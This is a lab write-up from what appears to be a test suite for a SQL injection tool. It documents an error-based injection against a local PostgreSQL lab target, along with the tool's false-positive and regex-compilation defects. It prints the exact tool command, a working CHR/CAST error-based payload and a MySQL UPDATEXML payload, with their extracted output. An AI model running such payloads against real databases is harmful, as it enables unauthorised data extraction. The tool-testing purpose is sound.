# LAB-11 — PostgreSQL error-based

**Target** `http://127.0.0.1:8000/pg/error?id=1`
**Transcript** [`../transcripts/LAB-11-postgres-error-based.txt`](../transcripts/LAB-11-postgres-error-based.txt)

## The sink

The PostgreSQL error text is reflected, and PostgreSQL is unusually generous —
it quotes the failing statement back:

```
Database error: unterminated quoted string at or near "'"
LINE 1: SELECT id,name,category,price FROM products WHERE id = 1'
                                                                ^
```

## The run

```sh
sqlex -u "http://127.0.0.1:8000/pg/error?id=1" -t E -b --flush-session \
      --banner --current-user --current-db
```

## Result

```
  Backend  : PostgreSQL
  Technique: error-based
  Title    : PostgreSQL AND error-based - WHERE or HAVING clause
  Payload  :  AND 9141=CAST(((CHR(114)||CHR(48)||CHR(111)||CHR(116)||CHR(104)||CHR(51)
              ||CHR(120)||CHR(52)||CHR(57)||CHR(126)))||1337::text||
              (CHR(126)||CHR(69)||CHR(78)||CHR(68)) AS NUMERIC)-- wXyW

[INFO] banner: 'PostgreSQL 16.14 on x86_64-pc-linux-musl, compiled by gcc (Alpine 15.2.0) 15.2.0, 64-bit'
[INFO] current user: 'lab'
[INFO] current database: 'public'
```

Casting a text marker to `NUMERIC` fails with `invalid input syntax for type
numeric: "r0oth3x49~<value>~END"`, which carries the value out. The marker is
built from `CHR()` calls rather than a literal — which turns out to matter.

## Defects this lab exposed

This lab produced the worst failure in the suite: a **false positive with the
wrong DBMS**.

```
Backend  : MySQL                                          <- target is PostgreSQL
Title    : MySQL >= 5.1 AND string error-based (UPDATEXML)
Payload  :  AND UPDATEXML(0,CONCAT_WS('(', '~','r0oth3x49','~'),0)#
Evidence : DBMS error message reflected the injected expression's result
```

PostgreSQL rejected that MySQL payload as a syntax error — and *echoed the
statement back*, marker and all. The detector searched the response body for its
marker, found it in its own request echo, and concluded the DBMS had evaluated
the expression. The technique, the DBMS and the payload were all wrong, reported
with `Confidence: confirmed`.

Evidence is now judged after removing any verbatim echo of the payload from the
response, so only a value the DBMS actually *computed* counts
([FIXES.md #9](../FIXES.md)). This is why the working payload's `CHR()`
construction matters: an echo cannot fake it.

The second defect was quieter: eight of the ten error-extraction regexes are
Python syntax (`(?isx)`, backreferences) that Go's RE2 refuses to compile, and
the search loop skips patterns that fail to compile without a word. The pattern
that matches PostgreSQL's format was one of them, so extraction returned nothing
even once detection was right (#10).
